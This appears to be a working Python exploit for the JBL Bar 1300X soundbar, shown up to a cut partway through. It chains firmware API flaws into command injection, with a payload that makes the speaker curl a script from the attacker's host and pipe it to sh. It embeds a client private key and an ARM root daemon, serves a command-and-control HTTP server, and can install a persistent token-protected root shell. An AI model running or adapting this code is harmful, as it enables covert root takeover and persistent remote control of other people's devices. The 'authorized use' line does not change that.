#!/usr/bin/env python3
"""
JBL Bar 1300X root access procedure (tested on firmware 25.52.31.80.00).

Chain:
  mTLS /httpapi.asp
    -> setAP2Reprovision: DES-ECB arbitrary write of a crafted TZif to /data/etc/license
    -> setSysSetting: relative timezone path makes /data/localtime point to it
    -> uploadDeviceLog: %Z filename formatting
    -> host HTTP server on port 80 delivers root bootstrap/C2
    -> restore localtime/license, optionally install a reboot-persistent
       token-protected root shell on the target.

Cross-platform (Windows/macOS/Linux), pure Python (no OpenSSL CLI needed).
If --target is omitted, the speaker is discovered via mDNS.

Use only on devices you own or are authorized to test.
"""
import argparse
import base64
import concurrent.futures
import http.client
import http.server
import ipaddress
import json
import os
import secrets
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time

TESTED_FIRMWARE = "25.52.31.80.00"
CLIENT_PEM_B64 = "LS0tLS1CRUdJTiBQUklWQVRFIEtFWS0tLS0tCk1JSUV2Z0lCQURBTkJna3Foa2lHOXcwQkFRRUZBQVNDQktnd2dnU2tBZ0VBQW9JQkFRRHdTVS9sRFF0SDBJQWsKY2JNeVlHUk1uQXZXNVE3MXBUdTdDbjZmTlJKUzM1b2thamIyb0xzV3Jra05lRlgxOTg5Y3hkSGwyaURpR2FiUQozbmFwR1Z5enlhdE0wWFFXQ2xWaS9FR3E1bTkwRDd3bFUwV2hMM0x0cFBBMnRkdG54REJLMmF4K2p6RWF2eXpiCmNhVHRESnFOTUVmM3FMeVhhZnhYUlowZWFUZ2I4Y3A2UXpNT1hJZmVDM2ZDTlZxSjdIQ3FZUndHNmlQK3Vaem4KUTVJUE1kdzJzVlRzT284TWNYWFJFZnhZMko3UVdpOVFHNGFocGtjQkF3Q0Y4QkZSUVpiZENPK3J6Vlk5TzMwOQo0YTh2anpjYXduZFZmcEJ6ZTJKakZWdG1CQ1ViWnFNRW9kaHpDTXI2emZxcnBYRk9wbk0relpKeUVMaVJKaUlQCjZLaUVLU3V0QWdNQkFBRUNnZ0VCQU5OWTZIa2pYQVN5azhONmJvK2swUlBCUFhpcXlObXZtRFlRS1FlSCtySUMKRXVac3RpTi9oSStTaEpiZ2ZWdDN1R0IxYndXcE1yc3NyTm1Ta3ZSeFptU013YXN6bjlPekN4K2htWERrZHF1egpHMTRKUEhsbDdzU3dDc2xVYzhOMWdMU1ZlVzlvSzF6SFFvRlNHQ3FZcDJnQVM0eStVZ01zS2RQcFd5Vmdqd1dqCmxtNUZ3V09BelErZ1dsR1gySXN0MEFnc2tJZDRNL2dsV1YvZkFIUDdvcDhkMFVUZUVIUzNqSmk4UGZuTlFocmIKbnBDVmtKQzZVODY5RVhMWUFpUEU3MUdEbkl3V09KazdWNVZPRGxLMUFuZEQ4dHFjTlBIall0eWhvVE1yb1FWUgpNZDJ5a2ZtOU96NUZuQmlZQ2pVeElTNE1iZDVlckE2cGZhaUEzQ1NSS0ZFQ2dZRUEvblZLbkJleCt2ZzZucjQ5CjJTd3JEbkFDa0E1T1ZVbWhyVmU1SkhRQVErNDNqckpvRVRxR1B6b21hUUVjcjJUTjVVTEt1NUZHRUxtN1BpOXcKQmZUMk5KWk42U0JMRldhNXIvdks5Ny9sWFlXZ0RFL2J6SzBrRFJ5UVd0YkhIR0N1Ukszc0ZZZXZPbGdiL2IzQwpPaTByN3V1cUR5dkxWOHNtZDBOcGlBOGNwRmNDZ1lFQThiNEpxYUROVklldFQ0ZVhDVVJKOE0vK25lNDdKNmEzClpmaTBBMEdrMnZDaE5ZclA3WFNvSEt1WUVsMlFibHpVNHFDOWZML0kxMERCeDloZUtlWHZoM3MvRHNuMG1UTVQKbTFaK0ZvOWtzRXdjNGt3Y1R6YnBWWFA1Mk5YUDJydlB6Wm5TUFNkS01jLzQ4Z3c2Yk5naUUzMTdRQ1lkaWpZZQpsOTcrNXVDSXpac0NnWUFTbVJRSThKcHJrM1VGWVRZNEIwaG1WNzE0TmZOM3ZGZjZ5V3lZdzNtNWZWSEdOamZ3Cittd1JkdmlUdUNjV2tyR1J6aDN2TTZFQlcvSFppN0lPWFdjWlZOc0E3UUZQNFNBMVFwd0ZHNXR5Q0hBNE5pWUUKZ2FzZTRqV1N6aHZqY1JXTG80S2IyRHp3Y0x3ckFaR09tdnFaRGRSeUkydExVV2ZRVTdjRTRNWGhKUUtCZ1FEUQovcDMxODlwd3NSZnB3T3lZQzF6dGY3UytMeDhmU2FnVzFhd3pnSVlZN3A1QTN2Q2lkdzk4TWZHNE53SE9HQjNJCmpIVWxxOXprRTgwMGpGL2tVekVCYlZEMzVTdTlZd1laYnU1MWJLVDlNZUJxMktoRTU5RlVtbjZ2c3pJUEJmNUMKM3pCK3hFQUZ6cXFJQUlCbVoza1dabzZ1eUFVVDMzUVZrcW5IU3VtYTd3S0JnREZhUVZwdlFMeDZPOVhkenJHOQpFTDR0V0pDUndUK0V6OHI0K3p0K0xrMDhuVW5JTFNPYlBnUTVIZ1JhUlhUN2dRNUd6U1pBdnFFb0NDMk8zZzBQCnJIRmE4NDY4UVBDbGtKMUxTa09qWHYrNW9YdTI3WHhRVk1YNDY1UDN3TTZQeUQraitXQXZlRW5WNjRPN0l3dTcKTnNSa0xYSkhGTVFtRlhjellaVXBnYzU3Ci0tLS0tRU5EIFBSSVZBVEUgS0VZLS0tLS0KLS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSURURENDQWpRQ0FRRXdEUVlKS29aSWh2Y05BUUVMQlFBd2JERUxNQWtHQTFVRUJoTUNWVk14RXpBUkJnTlYKQkFnTUNsTnZiV1V0VTNSaGRHVXhFVEFQQmdOVkJBb01DRXhwYm10d2JHRjVNUkV3RHdZRFZRUUxEQWhNYVc1cgpjR3hoZVRFaU1DQUdDU3FHU0liM0RRRUpBUllUYUdGeWJXRnVRR3hwYm10d2JHRjVMbU52YlRBZUZ3MHlNREExCk1USXdNalEzTXpOYUZ3MDBOekE1TWpjd01qUTNNek5hTUd3eEN6QUpCZ05WQkFZVEFsVlRNUk13RVFZRFZRUUkKREFwVGIyMWxMVk4wWVhSbE1SRXdEd1lEVlFRS0RBaE1hVzVyY0d4aGVURVJNQThHQTFVRUN3d0lUR2x1YTNCcwpZWGt4SWpBZ0Jna3Foa2lHOXcwQkNRRVdFMmhoY20xaGJrQnNhVzVyY0d4aGVTNWpiMjB3Z2dFaU1BMEdDU3FHClNJYjNEUUVCQVFVQUE0SUJEd0F3Z2dFS0FvSUJBUUR3U1UvbERRdEgwSUFrY2JNeVlHUk1uQXZXNVE3MXBUdTcKQ242Zk5SSlMzNW9rYWpiMm9Mc1dya2tOZUZYMTk4OWN4ZEhsMmlEaUdhYlEzbmFwR1Z5enlhdE0wWFFXQ2xWaQovRUdxNW05MEQ3d2xVMFdoTDNMdHBQQTJ0ZHRueERCSzJheCtqekVhdnl6YmNhVHRESnFOTUVmM3FMeVhhZnhYClJaMGVhVGdiOGNwNlF6TU9YSWZlQzNmQ05WcUo3SENxWVJ3RzZpUCt1WnpuUTVJUE1kdzJzVlRzT284TWNYWFIKRWZ4WTJKN1FXaTlRRzRhaHBrY0JBd0NGOEJGUlFaYmRDTytyelZZOU8zMDk0YTh2anpjYXduZFZmcEJ6ZTJKagpGVnRtQkNVYlpxTUVvZGh6Q01yNnpmcXJwWEZPcG5NK3paSnlFTGlSSmlJUDZLaUVLU3V0QWdNQkFBRXdEUVlKCktvWklodmNOQVFFTEJRQURnZ0VCQUVkQ0NVMnRoSnhFeGx1UlBCQVpGNHJaS0p5RHNkaXNiUnJEcW5JRUEzTnAKUUpNSCtOUGxQK0E2RnQyeHo0QnlMNjBIczdpMEcvaklSenFNN2RLaG1iSmNQLy96MzJGckJMR21PdUNFQVl0ZgpHTjhXWUdzU29LL0dqVjREZlQvZ2R1a3E3ZGdQTEh3RFk1VXV4SmZta0o0YnZ2cGxiWEVQYzhFNWdpbHR4bXNpCjF6UVhvbDJzVmIzVWw1VTI3bTBycHUrTXFkcnN6c3QxSEZxVWx0T2F6L2c1Ujd0OUg1UGQ1L2sxbnRSMkhKaksKMCtwL2xHcnJ1bURHczFnRXBXZm5Tc3ZJUFREVWY2dU5vQTZMZ1JCZ1N3b1p2VkhPNXBIcEZ6MlJtMk01Tmg5Ngp2L0RvNlhETEpKc0xJQXh4MUNicG5Od2s0U0VFRXhMb1JzdUNnd1NCRzhVPQotLS0tLUVORCBDRVJUSUZJQ0FURS0tLS0tCg=="
JBL_ROOTD_B64 = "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"

RESTORE_CMD = (
    'ok=0; '
    'if [ -e /data/localtime.bak ] && [ ! -d /data/localtime.bak ]; then '
    'rm -f /data/localtime /data/share/chrome/localtime; '
    'cp -a /data/localtime.bak /data/localtime; '
    'mkdir -p /data/share/chrome; '
    'cp -a /data/localtime.bak /data/share/chrome/localtime; ok=1; fi; '
    'if [ "$ok" = 0 ]; then '
    'rm -f /data/localtime /data/share/chrome/localtime; '
    'ln -s /usr/share/zoneinfo/UTC /data/localtime; '
    'mkdir -p /data/share/chrome; ln -s /usr/share/zoneinfo/UTC /data/share/chrome/localtime; fi; '
    'if [ -f /data/etc/license.org ]; then cp -f /data/etc/license.org /data/etc/license; fi; '
    'sync; echo RESTORE_DONE; ls -la /data/localtime /data/share/chrome/localtime /data/etc/license /data/localtime.bak 2>&1; '
    "date '+%Y-%m-%d %H:%M:%S %Z'"
)

STOP_C2_CMD = (
    ': > /run/.jbl1300x_stop; '
    '( sleep 2; rm -f /run/.jbl1300x_stop /run/.jbl1300x_out /run/.jbl1300x_proof ) '
    '>/dev/null 2>&1 &'
)

AGENT_SH = """#!/bin/sh
LOCK=/run/.jbl_agent.lock
if /bin/mkdir "$LOCK" 2>/dev/null; then
  while true; do
    /data/.jbl_persist/jbl_rootd >>/run/.jbl_agent.log 2>&1
    /bin/sleep 2
  done
fi
"""


def info(msg):
    print("[*] " + msg, flush=True)


def ok(msg):
    print("[+] " + msg, flush=True)


def warn(msg):
    print("[!] " + msg, flush=True)


def fatal(msg):
    print("[-] " + msg, file=sys.stderr, flush=True)
    raise SystemExit(1)


def local_ip_for(target_ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target_ip, 443))
        return s.getsockname()[0]
    finally:
        s.close()


# ---------------------------------------------------------------------------
# Self-contained pure-Python DES-ECB/PKCS7 (no OpenSSL or third-party package).
# Tables/core adapted from pyDes 2.0.1 by Todd Whiteman (MIT License):
# Copyright (c) Todd Whiteman
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
# The above copyright notice and this permission notice shall be included in
# all copies or substantial portions of the Software.
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.
# ---------------------------------------------------------------------------
_DES_PC1 = [56,48,40,32,24,16,8,0,57,49,41,33,25,17,9,1,58,50,42,34,26,18,10,2,59,51,43,35,62,54,46,38,30,22,14,6,61,53,45,37,29,21,13,5,60,52,44,36,28,20,12,4,27,19,11,3]
_DES_LEFT_ROT = [1,1,2,2,2,2,2,2,1,2,2,2,2,2,2,1]
_DES_PC2 = [13,16,10,23,0,4,2,27,14,5,20,9,22,18,11,3,25,7,15,6,26,19,12,1,40,51,30,36,46,54,29,39,50,44,32,47,43,48,38,55,33,52,45,41,49,35,28,31]
_DES_IP = [57,49,41,33,25,17,9,1,59,51,43,35,27,19,11,3,61,53,45,37,29,21,13,5,63,55,47,39,31,23,15,7,56,48,40,32,24,16,8,0,58,50,42,34,26,18,10,2,60,52,44,36,28,20,12,4,62,54,46,38,30,22,14,6]
_DES_EXP = [31,0,1,2,3,4,3,4,5,6,7,8,7,8,9,10,11,12,11,12,13,14,15,16,15,16,17,18,19,20,19,20,21,22,23,24,23,24,25,26,27,28,27,28,29,30,31,0]
_DES_SBOX = [
    [14,4,13,1,2,15,11,8,3,10,6,12,5,9,0,7,0,15,7,4,14,2,13,1,10,6,12,11,9,5,3,8,4,1,14,8,13,6,2,11,15,12,9,7,3,10,5,0,15,12,8,2,4,9,1,7,5,11,3,14,10,0,6,13],
    [15,1,8,14,6,11,3,4,9,7,2,13,12,0,5,10,3,13,4,7,15,2,8,14,12,0,1,10,6,9,11,5,0,14,7,11,10,4,13,1,5,8,12,6,9,3,2,15,13,8,10,1,3,15,4,2,11,6,7,12,0,5,14,9],
    [10,0,9,14,6,3,15,5,1,13,12,7,11,4,2,8,13,7,0,9,3,4,6,10,2,8,5,14,12,11,15,1,13,6,4,9,8,15,3,0,11,1,2,12,5,10,14,7,1,10,13,0,6,9,8,7,4,15,14,3,11,5,2,12],
    [7,13,14,3,0,6,9,10,1,2,8,5,11,12,4,15,13,8,11,5,6,15,0,3,4,7,2,12,1,10,14,9,10,6,9,0,12,11,7,13,15,1,3,14,5,2,8,4,3,15,0,6,10,1,13,8,9,4,5,11,12,7,2,14],
    [2,12,4,1,7,10,11,6,8,5,3,15,13,0,14,9,14,11,2,12,4,7,13,1,5,0,15,10,3,9,8,6,4,2,1,11,10,13,7,8,15,9,12,5,6,3,0,14,11,8,12,7,1,14,2,13,6,15,0,9,10,4,5,3],
    [12,1,10,15,9,2,6,8,0,13,3,4,14,7,5,11,10,15,4,2,7,12,9,5,6,1,13,14,0,11,3,8,9,14,15,5,2,8,12,3,7,0,4,10,1,13,11,6,4,3,2,12,9,5,15,10,11,14,1,7,6,0,8,13],
    [4,11,2,14,15,0,8,13,3,12,9,7,5,10,6,1,13,0,11,7,4,9,1,10,14,3,5,12,2,15,8,6,1,4,11,13,12,3,7,14,10,15,6,8,0,5,9,2,6,11,13,8,1,4,10,7,9,5,0,15,14,2,3,12],
    [13,2,8,4,6,15,11,1,10,9,3,14,5,0,12,7,1,15,13,8,10,3,7,4,12,5,6,11,0,14,9,2,7,11,4,1,9,12,14,2,0,6,10,13,15,3,5,8,2,1,14,7,4,10,8,13,15,12,9,0,3,5,6,11],
]
_DES_P = [15,6,19,20,28,11,27,16,0,14,22,25,4,17,30,9,1,7,23,13,31,26,2,8,18,12,29,5,21,10,3,24]
_DES_FP = [39,7,47,15,55,23,63,31,38,6,46,14,54,22,62,30,37,5,45,13,53,21,61,29,36,4,44,12,52,20,60,28,35,3,43,11,51,19,59,27,34,2,42,10,50,18,58,26,33,1,41,9,49,17,57,25,32,0,40,8,48,16,56,24]


def _des_bytes_to_bits(data):
    bits = []
    for ch in data:
        for i in range(7, -1, -1):
            bits.append((ch >> i) & 1)
    return bits


def _des_bits_to_bytes(bits):
    out = bytearray()
    for i in range(0, len(bits), 8):
        c = 0
        for b in bits[i:i + 8]:
            c = (c << 1) | b
        out.append(c)
    return bytes(out)


def _des_permute(table, block):
    return [block[x] for x in table]


def _des_subkeys(key8):
    kb = _des_permute(_DES_PC1, _des_bytes_to_bits(key8))
    left, right = kb[:28], kb[28:]
    keys = []
    for rot in _DES_LEFT_ROT:
        left = left[rot:] + left[:rot]
        right = right[rot:] + right[:rot]
        keys.append(_des_permute(_DES_PC2, left + right))
    return keys


def _des_encrypt_block(bits, subkeys):
    b = _des_permute(_DES_IP, bits)
    left, right = b[:32], b[32:]
    for k in subkeys:
        prev_right = right[:]
        right = _des_permute(_DES_EXP, right)
        right = [x ^ y for x, y in zip(right, k)]
        blocks = [right[i:i + 6] for i in range(0, 48, 6)]
        fused = [0] * 32
        pos = 0
        for j in range(8):
            s = blocks[j]
            row = (s[0] << 1) + s[5]
            col = (s[1] << 3) + (s[2] << 2) + (s[3] << 1) + s[4]
            v = _DES_SBOX[j][(row << 4) + col]
            fused[pos] = (v & 8) >> 3
            fused[pos + 1] = (v & 4) >> 2
            fused[pos + 2] = (v & 2) >> 1
            fused[pos + 3] = v & 1
            pos += 4
        right = _des_permute(_DES_P, fused)
        right = [x ^ y for x, y in zip(right, left)]
        left = prev_right
    return _des_permute(_DES_FP, right + left)


def des_ecb_pkcs7(data, key8):
    if len(key8) != 8:
        raise ValueError("DES key must be 8 bytes")
    pad_len = 8 - (len(data) % 8)
    data = data + bytes([pad_len]) * pad_len
    subkeys = _des_subkeys(key8)
    out = bytearray()
    for i in range(0, len(data), 8):
        out += _des_bits_to_bytes(_des_encrypt_block(_des_bytes_to_bits(data[i:i + 8]), subkeys))
    return bytes(out)


def build_tzif_data(host_ip):
    abbr = ("'&curl\t%s|sh;#" % host_ip).encode()
    if len(abbr) > 31:
        raise RuntimeError("host IPv4 too long for TZ abbreviation (%d > 31)" % len(abbr))
    if b":" in abbr or b" " in abbr or b"\n" in abbr:
        raise RuntimeError("invalid characters in TZ abbreviation")
    uuid = b"TZif2XXX"
    charcnt = len(abbr) + 1
    counts = struct.pack(">6I", 0, 0, 0, 0, 1, charcnt)
    # The license writer inserts uuid + "\n" then decrypted_data + "\n" then tokenid + "\n".
    # The newline after uuid falls inside TZif's reserved header bytes (offsets 5..19),
    # and the newline after decrypted_data is the opening newline of the v2 footer.
    hdr1 = b"TZif" + b"2" + uuid[5:8] + b"\n" + b"Y" * 11 + counts
    local = struct.pack(">iBB", 0, 0, 0)
    body1 = local + abbr + b"\x00"
    hdr2 = b"TZif" + b"2" + b"\x00" * 15 + counts
    body2 = local + abbr + b"\x00"
    tokenid = b"UTC0"
    tzfile = hdr1 + body1 + hdr2 + body2 + b"\n" + tokenid + b"\n"
    if tzfile[:8] != uuid or tzfile[8:9] != b"\n":
        raise RuntimeError("internal TZif header error")
    dec = tzfile[9 : -(len(tokenid) + 2)]
    if uuid + b"\n" + dec + b"\n" + tokenid + b"\n" != tzfile:
        raise RuntimeError("internal TZif split error")
    cipher = des_ecb_pkcs7(dec, uuid)
    data = {
        "token": base64.b64encode(cipher).decode(),
        "uuid": uuid.decode(),
        "checksum": "",
        "tokenid": tokenid.decode(),
    }
    return abbr, tzfile, data


class AppState:
    def __init__(self):
        self.lock = threading.Lock()
        self.pending = None
        self.out = None
        self.out_event = threading.Event()
        self.proof = None
        self.proof_event = threading.Event()
        self.bootstrap = b""
        self.files = {}


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"

    def log_message(self, fmt, *args):
        if getattr(self.server, "verbose", False):
            sys.stderr.write("[http] " + (fmt % args) + "\n")

    def _send(self, body, ctype="text/plain", code=200):
        if isinstance(body, str):
            body = body.encode()
        try:
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if body:
                self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        st = self.server.state
        if path == "/cmd":
            with st.lock:
                cmd = st.pending
                st.pending = None
            self._send(cmd or "")
        elif path.startswith("/f/"):
            name = os.path.basename(path[3:])
            data = st.files.get(name)
            if data is None:
                self._send(b"not found", code=404)
            else:
                self._send(data, ctype="application/octet-stream")
        else:
            self._send(st.bootstrap)

    def do_HEAD(self):
        self._send(b"")

    def do_POST(self):
        path = self.path.split("?", 1)[0]
        st = self.server.state
        try:
            clen = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            clen = 0
        clen = max(0, min(clen, 4 * 1024 * 1024))
        data = self.rfile.read(clen) if clen else b""
        if path == "/proof":
            with st.lock:
                st.proof = data
                st.proof_event.set()
            ok("Received root verification callback (%d bytes)" % len(data))
            self._send(b"OK")
        elif path == "/out":
            with st.lock:
                st.out = data
                st.out_event.set()
            self._send(b"OK")
        else:
            self._send(b"OK")


class AppServer(http.server.ThreadingHTTPServer):
    allow_reuse_address = (os.name != "nt")
    daemon_threads = True


class ServerManager:
    def __init__(self, target_ip, verbose=False):
        self.target_ip = target_ip
        self.verbose = verbose
        self.server = None
        self.internal_port = None
        self.redirect = False
        self.ipt = None
        self.rule_stop = threading.Event()
        self.rule_thread = None

    def _iptables(self, args, timeout=5):
        try:
            p = subprocess.run([self.ipt] + args, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=timeout)
            return p.returncode
        except Exception:
            return 1

    def _add_rules(self):
        port = str(self.internal_port)
        nat = ["-t", "nat", "-I", "PREROUTING", "1", "-s", self.target_ip + "/32",
               "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", port]
        flt = ["-I", "INPUT", "1", "-s", self.target_ip + "/32", "-p", "tcp", "--dport", port, "-j", "ACCEPT"]
        if self._iptables(nat) != 0:
            return False
        if self._iptables(flt) != 0:
            self._iptables(["-t", "nat", "-D", "PREROUTING", "-s", self.target_ip + "/32",
                            "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", port])
            return False
        return True

    def _maint_loop(self):
        port = str(self.internal_port)
        nat_check = ["-t", "nat", "-C", "PREROUTING", "-s", self.target_ip + "/32",
                     "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", port]
        nat_add = ["-t", "nat", "-I", "PREROUTING", "1", "-s", self.target_ip + "/32",
                   "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", port]
        flt_check = ["-C", "INPUT", "-s", self.target_ip + "/32", "-p", "tcp", "--dport", port, "-j", "ACCEPT"]
        flt_add = ["-I", "INPUT", "1", "-s", self.target_ip + "/32", "-p", "tcp", "--dport", port, "-j", "ACCEPT"]
        while not self.rule_stop.wait(1.0):
            if self._iptables(nat_check) != 0:
                self._iptables(nat_add)
            if self._iptables(flt_check) != 0:
                self._iptables(flt_add)

    def start(self, state):
        srv = None
        try:
            srv = AppServer(("0.0.0.0", 80), Handler)
            self.internal_port = 80
            self.redirect = False
        except OSError as e:
            if not (sys.platform.startswith("linux") and is_admin()):
                fatal("Cannot bind TCP port 80 (%s). Run as Administrator/root with port 80 free; the speaker must be able "
                      "to reach this machine on TCP 80. Windows: check 'netstat -ano | findstr :80', stop the service using "
                      "port 80, and allow inbound TCP 80 in Windows Firewall. macOS: stop the service using port 80 "
                      "(sudo lsof -iTCP:80 -sTCP:LISTEN) and allow incoming connections. Linux: install iptables or free "
                      "port 80." % e)
            self.ipt = shutil.which("iptables")
            if not self.ipt:
                fatal("Port 80 is in use and iptables is unavailable. Free port 80 or install iptables.")
            chosen = None
